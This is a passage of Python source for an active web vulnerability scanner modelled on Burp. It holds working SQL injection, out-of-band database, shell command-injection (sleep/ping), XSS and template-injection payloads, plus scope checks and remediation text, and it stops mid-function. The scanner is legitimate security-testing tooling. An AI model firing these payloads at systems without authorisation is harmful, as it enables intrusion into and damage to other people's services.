"""Active scanner (Burp "active scan"): sends attack payloads into every insertion
point of a request and reports confirmed behaviour as issues.

Insertion points: query parameters, body parameters (urlencoded, JSON top level,
multipart), cookies, the Referer / User-Agent headers, any header names the user
picks, and the last path segment —
plus *nested* data inside parameter/cookie values (URL-encoded, base64, JSON,
':' or '|' separated parts, up to three layers deep), re-encoded around the payload.

Checks (each stops at the first confirmed finding for that insertion point):
  * SQL injection — error-based, boolean-based (two independent true/false pairs
    against a stable baseline, payload reflections removed before comparing),
    time-based (see below),
    out-of-band (Oracle/MSSQL/PostgreSQL/MySQL payloads) when an OAST session runs.
  * Reflected XSS — a canary finds the reflection, its context (HTML text, comment,
    title/textarea/style, attribute with its quote, script string with its quote)
    decides the probe, and the probe must come back unencoded *in that same context*.
    A bare reflection in a URL attribute, an event handler or script code is
    reported as tentative.
  * Server-side template injection — ``A*B`` in several template syntaxes, the
    product must appear (and not be in the baseline).
  * OS command injection — output (shell arithmetic), time (sleep / ping), OAST.
  * Path traversal / file read — classic, absolute, stripped, URL/double-encoded,
    null-byte and prefix-preserving variants; /etc/passwd or win.ini must appear.
  * XXE (XML bodies) and XInclude (any parameter) — file read or OAST.
  * SSRF / external interaction — OAST URLs in URL-like parameters and headers.
  * Open redirect and CRLF / header injection.

Time-based checks run after everything else, one request at a time, so no other
scan traffic skews them. Five baseline samples measure the target's own jitter;
if it is too noisy the timing checks are skipped (and logged). A hit needs the
long delay, a fast 0-second control, and a shorter second delay that scales with it.

Only hosts in the scope captured when the scan started are contacted (fail-closed:
no scope, no scan; the Host header is checked too). The
attack request/response behind each finding is stored in History as ``scanner``
and linked from the issue.
"""
from __future__ import annotations

import asyncio
import base64
import binascii
import difflib
import html
import json
import statistics
import random
import re
import string
import time
from dataclasses import dataclass, field
from typing import Any, Awaitable, Callable, Optional
from urllib.parse import parse_qsl, quote, quote_plus, unquote, urlsplit, urlunsplit

import httpx

from blackwall import passive

# -- issue catalog (merged into the shared Issues catalog) --------------------------
passive.CATALOG.update({
    "sqli": {"sev": "high", "name": ("SQL enjeksiyonu", "SQL injection"),
        "desc": ("Parametre SQL sorgusuna kaçışsız giriyor; veritabanı okunabilir veya değiştirilebilir.",
                 "The parameter reaches an SQL query unescaped; the database can be read or changed."),
        "fix": ("Parametreli sorgu (prepared statement) kullanın.", "Use parameterised queries (prepared statements).")},
    "xss": {"sev": "high", "name": ("Yansıyan XSS (doğrulandı)", "Cross-site scripting (reflected)"),
        "desc": ("Gönderilen HTML/JS karakterleri yanıtta kodlanmadan dönüyor; tarayıcıda script çalıştırılabilir.",
                 "Injected HTML/JS characters come back unencoded, so script can run in the victim's browser."),
        "fix": ("Çıktıyı bağlamına göre kodlayın ve CSP ekleyin.", "Encode output for its context and add a CSP.")},
    "ssti": {"sev": "high", "name": ("Sunucu taraflı şablon enjeksiyonu", "Server-side template injection"),
        "desc": ("Şablon ifadesi sunucuda değerlendiriliyor; çoğu motorda kod çalıştırmaya varır.",
                 "A template expression is evaluated on the server; in most engines this leads to code execution."),
        "fix": ("Kullanıcı girdisini şablon olarak işlemeyin, yalnız veri olarak geçin.", "Never render user input as a template; pass it as data.")},
    "cmdi": {"sev": "high", "name": ("İşletim sistemi komut enjeksiyonu", "OS command injection"),
        "desc": ("Parametre bir kabuk komutuna giriyor; sunucuda komut çalıştırılabilir.",
                 "The parameter reaches a shell command; arbitrary commands can run on the server."),
        "fix": ("Kabuk çağırmayın; argümanları ayrı geçin ve girdiyi izin listesiyle doğrulayın.",
                "Avoid the shell; pass arguments separately and validate input against an allow-list.")},
    "path-traversal": {"sev": "high", "name": ("Path traversal / dosya okuma", "Path traversal"),
        "desc": ("Parametreyle sunucudaki rastgele dosyalar okunabiliyor.", "Arbitrary files on the server can be read through the parameter."),
        "fix": ("Dosya adını izin listesiyle eşleyin, yolu kanonikleştirip temel dizin içinde olduğunu doğrulayın.",
                "Map file names via an allow-list; canonicalise the path and verify it stays in the base directory.")},
    "xxe": {"sev": "high", "name": ("XML dış varlık (XXE) enjeksiyonu", "XML external entity injection"),
        "desc": ("XML ayrıştırıcı dış varlıkları çözüyor; dosya okuma ve SSRF mümkün.",
                 "The XML parser resolves external entities: file read and SSRF are possible."),
        "fix": ("Ayrıştırıcıda DTD ve dış varlıkları kapatın.", "Disable DTDs and external entities in the parser.")},
    "xinclude": {"sev": "high", "name": ("XInclude enjeksiyonu", "XInclude injection"),
        "desc": ("Parametre sunucu tarafında bir XML belgesine giriyor ve XInclude işleniyor.",
                 "The parameter is placed into a server-side XML document and XInclude is processed."),
        "fix": ("XInclude işlemeyi kapatın, girdiyi XML'e eklemeden önce kodlayın.", "Disable XInclude and encode input before embedding it in XML.")},
    "ssrf": {"sev": "high", "name": ("SSRF / dış servis etkileşimi", "SSRF / external service interaction"),
        "desc": ("Sunucu, enjekte edilen alan adına DNS/HTTP isteği yaptı (OAST).",
                 "The server made a DNS/HTTP request to the injected domain (OAST)."),
        "fix": ("Sunucu taraflı istek hedeflerini izin listesine göre doğrulayın, iç ağa erişimi engelleyin.",
                "Validate server-side request targets against an allow-list and block internal destinations.")},
    "xss-blind": {"sev": "high", "name": ("Kör / kayıtlı XSS (OAST)", "Blind / stored cross-site scripting (OAST)"),
        "desc": ("Enjekte edilen HTML daha sonra bir tarayıcıda (ör. yönetici paneli) çalıştı ve OAST alan adından kaynak yükledi.",
                 "Injected HTML later ran in a browser (e.g. an admin view) and loaded a resource from the OAST domain."),
        "fix": ("Girdiyi saklarken değil gösterirken bağlamına göre kodlayın; CSP ekleyin.",
                "Encode the value for its context wherever it is displayed; add a CSP.")},
    "oob-interaction": {"sev": "high", "name": ("Bant dışı etkileşim (OAST)", "Out-of-band interaction (OAST)"),
        "desc": ("Enjekte edilen payload sunucunun dış bir alan adına bağlanmasına yol açtı; kör enjeksiyon kanıtı.",
                 "An injected payload made the server contact an external domain: evidence of blind injection."),
        "fix": ("Ayrıntıda belirtilen kontrol türüne göre düzeltin.", "Fix according to the check named in the detail.")},
    "open-redirect-active": {"sev": "medium", "name": ("Açık yönlendirme (doğrulandı)", "Open redirection (confirmed)"),
        "desc": ("Parametre, yanıtı dış bir alan adına yönlendiriyor.", "The parameter redirects the response to an external domain."),
        "fix": ("Yönlendirme hedefini izin listesine göre doğrulayın.", "Validate redirect targets against an allow-list.")},
    "crlf": {"sev": "medium", "name": ("CRLF / header enjeksiyonu", "HTTP response header injection"),
        "desc": ("Parametredeki CRLF yanıta yeni header ekliyor (response splitting, cookie set).",
                 "CRLF in the parameter adds new response headers (response splitting, setting cookies)."),
        "fix": ("Header değerlerinden CR/LF karakterlerini temizleyin.", "Strip CR/LF from header values.")},
})

CHECKS = ("sqli", "xss", "bxss", "ssti", "cmdi", "traversal", "xxe", "ssrf", "redirect", "crlf")
IP_KINDS = ("query", "body", "cookie", "header", "path", "nested")
URLISH_NAMES = re.compile(r"(?i)(url|uri|link|href|src|dest|redirect|redir|next|return|goto|target|feed|host|"
                          r"site|domain|callback|webhook|image|img|path|file|stockapi|api)")
FILEISH_NAMES = re.compile(r"(?i)(file|filename|path|doc|document|page|template|include|img|image|name|folder|dir|load)")
# Header names the user may add as insertion points: an RFC 7230 token, and not one
# that frames or routes the request (or has an insertion-point kind of its own).
_HEADER_TOKEN = re.compile(r"[!#$%&'*+.^_`|~0-9A-Za-z-]{1,100}")
FORBIDDEN_HEADERS = frozenset({"host", "content-length", "transfer-encoding", "cookie", "connection",
                               "keep-alive", "proxy-connection", "te", "trailer", "upgrade", "expect"})
PASSWD = re.compile(r"root:[^:\n]*:0:0:")
WININI = re.compile(r"(?i)\[fonts\]|; for 16-bit app support")


def _rand(n: int = 8) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


# -- request model + insertion points -------------------------------------------------
@dataclass
class Base:
    method: str
    url: str
    headers: list[tuple[str, str]]
    body: bytes

    @property
    def ctype(self) -> str:
        return next((v.lower() for k, v in self.headers if k.lower() == "content-type"), "")


@dataclass
class InsertionPoint:
    kind: str           # query | body | json | multipart | cookie | header | path | xml
    name: str
    value: str
    index: int = 0      # position among same-kind points
    # Nested data inside the value (outermost first): ("url",), ("b64", urlsafe, padded),
    # ("json", key), ("split", sep, i). `value` is then the innermost piece and
    # `outer` the whole value of the parameter/cookie it lives in.
    layers: tuple = ()
    outer: str = ""

    @property
    def label(self) -> str:
        if not self.layers:
            return f"{self.kind}:{self.name}"
        return f"{self.kind}:{self.name} [{' → '.join(_layer_label(l) for l in self.layers)}]"


# -- nested data (Burp: "scan nested insertion points") ---------------------------------
NESTED_MAX_DEPTH = 3
NESTED_MAX_POINTS = 12          # per parameter
_B64 = re.compile(r"^[A-Za-z0-9+/_-]{8,}={0,2}$")


def _layer_label(layer: tuple) -> str:
    if layer[0] == "split":
        return f"split {layer[1]!r} #{layer[2]}"
    if layer[0] == "json":
        return f"json {layer[1]}"
    return layer[0]


def _b64_decode(v: str) -> Optional[tuple[str, bool, bool]]:
    """Decoded text if ``v`` looks like base64 of readable text: (text, urlsafe, padded)."""
    if not _B64.match(v) or v.isdigit() or v.isalpha():
        return None
    urlsafe = "-" in v or "_" in v
    try:
        raw = (base64.urlsafe_b64decode if urlsafe else base64.b64decode)(v + "=" * (-len(v) % 4))
        text = raw.decode("utf-8")
    except (binascii.Error, ValueError, UnicodeDecodeError):
        return None
    if not text or any(ord(ch) < 0x20 and ch not in "\t\r\n" for ch in text):
        return None
    return text, urlsafe, v.endswith("=")


def _nested(value: str, layers: tuple, depth: int, out: list[tuple[tuple, str]]) -> None:
    """Collect (layers, piece) for every piece of nested data inside ``value``."""
    if depth >= NESTED_MAX_DEPTH or len(value) > 4000 or len(out) >= NESTED_MAX_POINTS:
        return
    if re.search(r"%[0-9A-Fa-f]{2}", value):
        dec = unquote(value)
        if dec != value:
            _nested(dec, layers + (("url",),), depth + 1, out)
            return
    s = value.strip()
    if s.startswith("{"):
        try:
            obj = json.loads(s)
        except ValueError:
            obj = None
        if isinstance(obj, dict):
            for k, v in obj.items():
                if isinstance(v, (str, int, float)) and not isinstance(v, bool):
                    out.append((layers + (("json", k),), str(v)))
                    if isinstance(v, str):
                        _nested(v, layers + (("json", k),), depth + 1, out)
            return
    b = _b64_decode(value)
    if b:
        text, urlsafe, padded = b
        lay = layers + (("b64", urlsafe, padded),)
        out.append((lay, text))
        _nested(text, lay, depth + 1, out)
        return
    if "://" not in value:
        for sep in (":", "|"):
            parts = value.split(sep)
            if 1 < len(parts) <= 8 and all(parts):
                for i, part in enumerate(parts):
                    out.append((layers + (("split", sep, i),), part))
                    _nested(part, layers + (("split", sep, i),), depth + 1, out)
                return


def _wrap(outer: str, layers: tuple, payload: str) -> str:
    """Put ``payload`` at the innermost layer of ``outer`` and re-encode outwards."""
    if not layers:
        return payload
    step, rest = layers[0], layers[1:]
    if step[0] == "url":
        return quote(_wrap(unquote(outer), rest, payload), safe="")
    if step[0] == "b64":
        _, urlsafe, padded = step
        text = _b64_decode(outer)[0]
        enc = (base64.urlsafe_b64encode if urlsafe else base64.b64encode)(
            _wrap(text, rest, payload).encode("utf-8")).decode("ascii")
        return enc if padded else enc.rstrip("=")
    if step[0] == "json":
        obj = json.loads(outer)
        compact = ", " not in outer and ": " not in outer
        obj[step[1]] = _wrap(str(obj[step[1]]), rest, payload)
        return json.dumps(obj, separators=(",", ":") if compact else (", ", ": "))
    if step[0] == "split":
        parts = outer.split(step[1])
        parts[step[2]] = _wrap(parts[step[2]], rest, payload)
        return step[1].join(parts)
    raise ValueError(f"unknown layer {step!r}")


def nested_points(ip: "InsertionPoint") -> list["InsertionPoint"]:
    found: list[tuple[tuple, str]] = []
    _nested(ip.value, (), 0, found)
    return [InsertionPoint(ip.kind, ip.name, piece, ip.index, layers=lay, outer=ip.value)
            for lay, piece in found[:NESTED_MAX_POINTS]]


def _enc(s: str) -> str:
    return quote(s, safe="")


def normalize_header_names(names: list[str]) -> list[str]:
    """Validated, de-duplicated header names; ValueError names the first bad one."""
    out: list[str] = []
    for n in names or []:
        n = (n or "").strip()
        if not n:
            continue
        if not _HEADER_TOKEN.fullmatch(n) or n.lower() in FORBIDDEN_HEADERS:
            raise ValueError(n[:60])
        if n.lower() not in {x.lower() for x in out}:
            out.append(n)
    return out[:20]


def insertion_points(base: Base, kinds: tuple[str, ...] = IP_KINDS,
                     header_names: tuple[str, ...] | list[str] = ()) -> list[InsertionPoint]:
    out: list[InsertionPoint] = []
    sp = urlsplit(base.url)
    if "query" in kinds:
        for i, (k, v) in enumerate(parse_qsl(sp.query, keep_blank_values=True)):
            out.append(InsertionPoint("query", k, v, i))
    if "body" in kinds and base.body:
        ct = base.ctype
        if "json" in ct:
            try:
                obj = json.loads(base.body)
                if isinstance(obj, dict):
                    for k, v in obj.items():
                        if isinstance(v, (str, int, float)) and not isinstance(v, bool):
                            out.append(InsertionPoint("json", k, str(v)))
            except ValueError:
                pass
        elif "multipart/form-data" in ct:
            try:
                text = base.body.decode("utf-8")
                for m in re.finditer(r'name="([^"]+)"(?![^\r\n]*filename=)[^\r\n]*\r?\n(?:[^\r\n]+\r?\n)*\r?\n([^\r\n]*)', text):
                    out.append(InsertionPoint("multipart", m.group(1), m.group(2)))
            except UnicodeDecodeError:
                pass
        elif "xml" in ct or base.body.lstrip()[:5] in (b"<?xml", b"<"):
            out.append(InsertionPoint("xml", "(body)", ""))
        else:
            try:
                for i, (k, v) in enumerate(parse_qsl(base.body.decode("utf-8"), keep_blank_values=True)):
                    out.append(InsertionPoint("body", k, v, i))
            except UnicodeDecodeError:
                pass
    if "cookie" in kinds:
        for k, v in base.headers:
            if k.lower() == "cookie":
                for i, part in enumerate(v.split(";")):
                    n, sep, val = part.strip().partition("=")
                    if sep and n:
                        out.append(InsertionPoint("cookie", n, val, i))
    if "header" in kinds:
        present = {k.lower(): v for k, v in base.headers}
        out.append(InsertionPoint("header", "Referer", present.get("referer", f"{sp.scheme}://{sp.netloc}/")))
        out.append(InsertionPoint("header", "User-Agent", present.get("user-agent", "Mozilla/5.0")))
    if header_names:
        present = {k.lower(): v for k, v in base.headers}
        have = {ip.name.lower() for ip in out if ip.kind == "header"}
        for n in header_names:
            if n.lower() not in have:
                have.add(n.lower())
                out.append(InsertionPoint("header", n, present.get(n.lower(), "")))
    if "path" in kinds:
        seg = sp.path.rsplit("/", 1)[-1]
        if seg:
            out.append(InsertionPoint("path", "(last segment)", seg))
    if "nested" in kinds:
        out += [n for ip in list(out) if ip.kind in ("query", "body", "json", "cookie", "multipart")
                for n in nested_points(ip)]
    return out


def build(base: Base, ip: InsertionPoint, value: str, raw: bool = False) -> tuple[str, list, bytes]:
    """Request with ``ip`` set to ``value`` (URL-encoded unless ``raw``)."""
    if ip.layers:
        # Nested point: rebuild the whole parameter value around the payload.
        value = _wrap(ip.outer, ip.layers, value)
        ip = InsertionPoint(ip.kind, ip.name, ip.outer, ip.index)
    url, headers, body = base.url, list(base.headers), base.body
    if ip.kind in ("query", "body"):
        src = urlsplit(url).query if ip.kind == "query" else body.decode("utf-8", "replace")
        parts = src.split("&")
        n = -1
        for i, p in enumerate(parts):
            if p == "" and src == "":
                continue
            n += 1
            if n == ip.index:
                k = p.split("=", 1)[0]
                parts[i] = f"{k}={value if raw else _enc(value)}"
                break
        new = "&".join(parts)
        if ip.kind == "query":
            sp = urlsplit(url)
            url = urlunsplit((sp.scheme, sp.netloc, sp.path, new, sp.fragment))
        else:
            body = new.encode("utf-8")
    elif ip.kind == "json":
        obj = json.loads(body)
        obj[ip.name] = value
        body = json.dumps(obj).encode("utf-8")
    elif ip.kind == "multipart":
        text = body.decode("utf-8")
        text = re.sub(r'(name="' + re.escape(ip.name) + r'"(?![^\r\n]*filename=)[^\r\n]*\r?\n(?:[^\r\n]+\r?\n)*\r?\n)[^\r\n]*',
                      lambda m: m.group(1) + value, text, count=1)
        body = text.encode("utf-8")
    elif ip.kind == "cookie":
        new = []
        for k, v in headers:
            if k.lower() == "cookie":
                parts = [p.strip() for p in v.split(";")]
                for i, p in enumerate(parts):
                    if i == ip.index:
                        # Cookies are not URL-decoded by servers: send the payload as is,
                        # only ';' (cookie separator) and line breaks are neutralised.
                        safe = value.replace(";", "%3B").replace("\r", "").replace("\n", "")
                        parts[i] = f"{ip.name}={value if raw else safe}"
                v = "; ".join(parts)
            new.append((k, v))
        # the cookie jar / a macro re-login must not put the real value back
        new.append(("X-Blackwall-Keep-Cookie", ip.name))
        headers = new
    elif ip.kind == "header":
        headers = [(k, v) for k, v in headers if k.lower() != ip.name.lower()] + [(ip.name, value.replace("\r", "").replace("\n", ""))]
    elif ip.kind == "path":
        sp = urlsplit(url)
        head = sp.path.rsplit("/", 1)[0]
        url = urlunsplit((sp.scheme, sp.netloc, head + "/" + (value if raw else _enc(value)), sp.query, sp.fragment))
    elif ip.kind == "xml":
        body = value.encode("utf-8")
    return url, headers, body


# -- responses ---------------------------------------------------------------------------
@dataclass
class Resp:
    status: Optional[int]
    text: str
    headers: list[tuple[str, str]]
    elapsed: float
    error: Optional[str] = None
    req: Optional[httpx.Request] = None
    raw: Optional[httpx.Response] = field(default=None, repr=False)

    def header(self, name: str) -> str:
        n = name.lower()
        return next((v for k, v in self.headers if k.lower() == n), "")


def strip_reflections(text: str, payloads: tuple[str, ...] | list[str]) -> str:
    """``text`` without the payloads as the page may echo them (raw, HTML- or URL-encoded)."""
    for p in payloads:
        if not p:
            continue
        for form in sorted({p, html.escape(p), html.escape(p, quote=False), quote(p, safe=""),
                            quote_plus(p, safe="")}, key=len, reverse=True):
            text = text.replace(form, "")
    return text


def similar(a: Resp, b: Resp, payloads: tuple[str, ...] | list[str] = ()) -> bool:
    """Same status and (nearly) the same body. ``payloads`` are removed from both
    bodies first, so a page that echoes the injected value does not look changed."""
    if a.status != b.status:
        return False
    ta, tb = (strip_reflections(a.text, payloads), strip_reflections(b.text, payloads)) if payloads \
        else (a.text, b.text)
    x, y = ta[:8000], tb[:8000]
    if ta == tb:
        return True
    la, lb = len(ta), len(tb)
    if max(la, lb) and abs(la - lb) / max(la, lb) > 0.05:
        return False
    return difflib.SequenceMatcher(None, x, y, autojunk=False).ratio() > 0.97


# -- the scan context --------------------------------------------------------------------
@dataclass
class Ctx:
    base: Base
    send: Callable[[str, list, bytes], Awaitable[Resp]]
    report: Callable[..., None]
    oast_new: Callable[[str], Optional[str]]
    baseline: Resp
    stable: bool
    sleep_s: int = 5
    time_checks: bool = True
    timing_base: float = 0.0          # median baseline latency (s), set before timing checks

    async def attack(self, ip: InsertionPoint, value: str, raw: bool = False) -> Resp:
        url, headers, body = build(self.base, ip, value, raw)
        return await self.send(url, headers, body)


def _snippet(text: str, needle: str, pad: int = 80) -> str:
    i = text.find(needle)
    if i < 0:
        return ""
    return text[max(0, i - pad): i + len(needle) + pad]


# -- checks -------------------------------------------------------------------------------
async def check_sqli(c: Ctx, ip: InsertionPoint) -> None:
    base_err = passive.SQL_ERRORS.search(c.baseline.text)
    for q in ("'", '"', "\\"):
        r = await c.attack(ip, ip.value + q)
        m = passive.SQL_ERRORS.search(r.text)
        if m and not base_err:
            c.report("sqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
            return
    # boolean-based (needs a stable page)
    if c.stable:
        pairs_str = [("' AND '1'='1", "' AND '1'='2"), ("' AND 'bw'='bw", "' AND 'bw'='wb")]
        pairs_num = [(" AND 1=1", " AND 1=2"), (" AND 7>3", " AND 7<3")]
        for pairs in ([pairs_str, pairs_num] if ip.value.lstrip("-").isdigit() else [pairs_str]):
            confirmed = 0
            for t, f in pairs:
                rt = await c.attack(ip, ip.value + t)
                rf = await c.attack(ip, ip.value + f)
                if (similar(rt, c.baseline, [t]) and not similar(rf, c.baseline, [f])
                        and not similar(rf, rt, [t, f])):
                    confirmed += 1
                    last = (t, f, rt, rf)
                else:
                    break
            if confirmed == len(pairs):
                t, f, rt, rf = last
                c.report("sqli", ip, ip.value + t,
                         f"boolean-based: '{t}' → same as baseline ({rt.status}, {len(rt.text)} B); "
                         f"'{f}' → different ({rf.status}, {len(rf.text)} B)", rf, "firm")
                return
    # (time-based: check_sqli_time, run later on its own)
    # out-of-band
    dom = c.oast_new(f"sqli {ip.label}")
    if dom:
        for p in (f"'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % r SYSTEM \"http://{dom}/\"> %r;]>'),'/l') FROM dual)--",
                  f"';exec master..xp_dirtree '//{dom}/a'--",
                  f"';copy (select '') to program 'nslookup {dom}'--",
                  f"' AND LOAD_FILE('\\\\\\\\{dom}\\\\a')-- -"):
            await c.attack(ip, ip.value + p)


# -- time-based checks --------------------------------------------------------------------
# "{N}" is the delay in seconds, "{N1}" the delay + 1 (ping counts). Our own constants.
SQLI_TIME_FORMS = ("'||pg_sleep({N})--", "' AND SLEEP({N})-- -", "'; WAITFOR DELAY '0:0:{N}'--",
                   "'||dbms_pipe.receive_message(('a'),{N})--", "' AND (SELECT {N} FROM (SELECT SLEEP({N}))x)-- -")
SQLI_TIME_FORMS_NUM = (" AND SLEEP({N})", ";SELECT pg_sleep({N})--")
CMDI_TIME_FORMS = ("||ping -c {N1} 127.0.0.1||", ";sleep {N};", "|sleep {N}", "$(sleep {N})", "`sleep {N}`",
                   "&& sleep {N} &&", "& ping -n {N1} 127.0.0.1 &")
TIMING_SAMPLES = 5            # baseline requests that measure the target's own jitter
TIMING_NOISE_RATIO = 0.25     # skip timing when the jitter exceeds this share of the short delay


def _fill(form: str, n: int) -> str:
    return form.replace("{N1}", str(n + 1)).replace("{N}", str(n))


def timing_delays(sleep_s: int) -> tuple[int, int]:
    """(long, short) delays: the second, shorter one must scale with the first."""
    return sleep_s, max(1, sleep_s // 2)


def timing_too_noisy(samples: list[float], sleep_s: int) -> bool:
    return max(samples) - min(samples) > TIMING_NOISE_RATIO * timing_delays(sleep_s)[1]


def _delay_fits(delta: float, n: int) -> bool:
    return 0.85 * n <= delta <= 2 * n + 3


async def _timed(c: Ctx, ip: InsertionPoint, form: str) -> Optional[str]:
    """Long delay seen, the 0-second control is fast, and a shorter delay scales with
    it → evidence text; else None. Latencies are measured against ``c.timing_base``."""
    n1, n2 = timing_delays(c.sleep_s)
    r1 = await c.attack(ip, ip.value + _fill(form, n1))
    d1 = r1.elapsed - c.timing_base
    if r1.error or not _delay_fits(d1, n1):
        return None
    r0 = await c.attack(ip, ip.value + _fill(form, 0))
    d0 = r0.elapsed - c.timing_base
    if r0.error or d0 >= 0.85 * n2:
        return None
    r2 = await c.attack(ip, ip.value + _fill(form, n2))
    d2 = r2.elapsed - c.timing_base
    if r2.error or not _delay_fits(d2, n2) or d1 - d2 < 0.5 * (n1 - n2):
        return None
    return (f"time-based: {n1}s → +{d1:.1f}s, {n2}s → +{d2:.1f}s, 0s control +{d0:.1f}s "
            f"(baseline median {c.timing_base:.2f}s)")


async def check_sqli_time(c: Ctx, ip: InsertionPoint) -> None:
    forms = SQLI_TIME_FORMS + (SQLI_TIME_FORMS_NUM if ip.value.lstrip("-").isdigit() else ())
    for form in forms:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("sqli", ip, p, ev, r, "firm")
            return


async def check_cmdi_time(c: Ctx, ip: InsertionPoint) -> None:
    for form in CMDI_TIME_FORMS:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("cmdi", ip, p, ev, r, "firm")
            return


TIME_CHECK_FUNCS = {"sqli": check_sqli_time, "cmdi": check_cmdi_time}


# -- reflected XSS: where does the reflection land? ---------------------------------------
_XSS_WINDOW = 20_000                       # characters before a reflection that are parsed
_RAW_TEXT_TAGS = ("title", "textarea", "style")
_URL_ATTRS = frozenset({"href", "src", "action", "formaction", "data", "poster", "background",
                        "srcdoc", "xlink:href"})
_TAG_OPEN = re.compile(r"<[a-z]")


@dataclass(frozen=True)
class XssCtx:
    kind: str           # html | comment | rawtext | attr | script
    quote: str = ""     # open quote (attr value / JS string), "" if none
    tag: str = ""       # rawtext element
    attr: str = ""      # attribute name ("" if the reflection is not in a value)


def _js_open_quote(code: str) -> str:
    """Quote of the JS string open at the end of ``code`` ("" if none); honours escapes."""
    q, esc = "", False
    for ch in code:
        if q:
            if esc:
                esc = False
            elif ch == "\\":
                esc = True
            elif ch == q:
                q = ""
        elif ch in "\"'`":
            q = ch
    return q


def _in_tag(tagtext: str) -> Optional[str]:
    """For text starting at a '<name', the open attribute quote ("" if none) while still
    inside the tag, or None if the tag was already closed by an unquoted '>'."""
    q = ""
    for ch in tagtext:
        if q:
            if ch == q:
                q = ""
        elif ch in "\"'":
            q = ch
        elif ch == ">":
            return None
    return q


def xss_context(text: str, pos: int) -> XssCtx:
    """Parsing context of ``text`` at ``pos`` (a light HTML tokenizer, enough for scanning)."""
    start = max(0, pos - _XSS_WINDOW)
    w = text[start:pos]
    lw = w.lower()
    if lw.rfind("<!--") > lw.rfind("-->"):
        return XssCtx("comment")
    so = lw.rfind("<script")
    if so > lw.rfind("</script"):
        gt = lw.find(">", so)
        if gt != -1:
            return XssCtx("script", quote=_js_open_quote(w[gt + 1:]))
    for tag in _RAW_TEXT_TAGS:
        o = lw.rfind("<" + tag)
        if o > lw.rfind("</" + tag) and lw.find(">", o) != -1:
            return XssCtx("rawtext", tag=tag)
    opens = list(_TAG_OPEN.finditer(lw))
    if opens:
        lt = opens[-1].start()
        q = _in_tag(w[lt:])
        if q is not None:
            tagtext = lw[lt:]
            if q:
                vstart = tagtext.rfind(q)
                m = re.search(r"([a-z_:][-a-z0-9_:.]*)\s*=\s*$", tagtext[:vstart])
            else:
                m = re.search(r"([a-z_:][-a-z0-9_:.]*)\s*=\s*[^\s\"'>=]*$", tagtext)
            return XssCtx("attr", quote=q, attr=m.group(1) if m else "")
    return XssCtx("html")


def _xss_contexts(text: str, canary: str, limit: int = 3) -> list[XssCtx]:
    out: list[XssCtx] = []
    for i, m in enumerate(re.finditer(re.escape(canary), text)):
        if i >= 10 or len(out) >= limit:
            break
        c = xss_context(text, m.start())
        if c not in out:
            out.append(c)
    return out


def _xss_probes(c: XssCtx, mark: str) -> list[tuple[str, str, bool]]:
    """(payload suffix, literal that must come back, whether it must sit in the same quote)."""
    if c.kind == "html":
        return [(f"<{mark}>", f"<{mark}>", False)]
    if c.kind == "comment":
        return [(f"--><{mark}>", f"--><{mark}>", False)]
    if c.kind == "rawtext":
        return [(f"</{c.tag}><{mark}>", f"</{c.tag}><{mark}>", False)]
    if c.kind == "attr":
        if c.quote:
            return [(f"{c.quote} {mark}=1", f"{c.quote} {mark}=1", True)]
        return [(f" {mark}=1", f" {mark}=1", True), (f"><{mark}>", f"><{mark}>", True)]
    # script
    probes = [(f"</script><{mark}>", f"</script><{mark}>", False)]
    if c.quote:
        probes.insert(0, (f"{c.quote}-{mark}-{c.quote}", f"{c.quote}-{mark}", True))
    else:
        probes.insert(0, (f";{mark}(1);", f";{mark}(1);", True))
    return probes


def _found_in_context(text: str, literal: str, c: XssCtx, same_quote: bool) -> bool:
    """``literal`` occurs at a position whose context is ``c`` (kind, and quote if asked)."""
    for i, m in enumerate(re.finditer(re.escape(literal), text)):
        if i >= 10:
            break
        at = xss_context(text, m.start())
        if at.kind == c.kind and (not same_quote or at.quote == c.quote):
            return True
    return False


def _tentative(c: XssCtx) -> Optional[str]:
    if c.kind == "attr" and c.attr.startswith("on"):
        return f"reflected inside the {c.attr} event handler"
    if c.kind == "attr" and c.attr in _URL_ATTRS:
        return f"reflected inside the {c.attr} attribute"
    if c.kind == "script" and not c.quote:
        return "reflected into script code"
    return None


async def check_xss(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    if canary not in r.text:
        return
    tentative: Optional[tuple[str, Resp]] = None
    for ctx in _xss_contexts(r.text, canary):
        for suffix, literal, same_quote in _xss_probes(ctx, "bwx" + _rand(5)):
            payload = ip.value + canary + suffix
            rr = await c.attack(ip, payload)
            # canary + literal contiguous: an escape inserted between them (\' in a JS
            # string) or any encoding breaks the match.
            if _found_in_context(rr.text, canary + literal, ctx, same_quote):
                where = ctx.kind + (f" ({ctx.attr})" if ctx.attr else "") + (f" quote {ctx.quote}" if ctx.quote else "")
                c.report("xss", ip, payload, f"context: {where}; probe returned unencoded in the same context: "
                         f"{_snippet(rr.text, literal, 60)}", rr, "firm")
                return
        if ctx.kind == "attr" and ctx.attr in _URL_ATTRS - {"srcdoc"}:
            # The value may *be* the URL: try a javascript: URL as the whole value.
            js = f"javascript:bwx{_rand(5)}(1)"
            rr = await c.attack(ip, js)
            for m in re.finditer(re.escape(js), rr.text):
                at = xss_context(rr.text, m.start())
                if at.kind == "attr" and at.attr == ctx.attr and rr.text[:m.start()].rstrip()[-1:] in ("=", '"', "'"):
                    c.report("xss", ip, js, f"context: {ctx.attr} attribute value is the injected javascript: URL: "
                             f"{_snippet(rr.text, js, 60)}", rr, "firm")
                    return
        why = _tentative(ctx)
        if why and tentative is None:
            tentative = (why, r)
    if tentative:
        c.report("xss", ip, ip.value + canary, f"{tentative[0]}; no breakout confirmed, check by hand: "
                 f"{_snippet(tentative[1].text, canary, 60)}", tentative[1], "tentative")


async def check_ssti(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod in c.baseline.text:
        return
    for tpl in ("{{%d*%d}}", "${%d*%d}", "<%%= %d*%d %%>", "#{%d*%d}", "*{%d*%d}", "${{%d*%d}}",
                "}}{{%d*%d}}", "{%%print(%d*%d)%%}", "@(%d*%d)"):
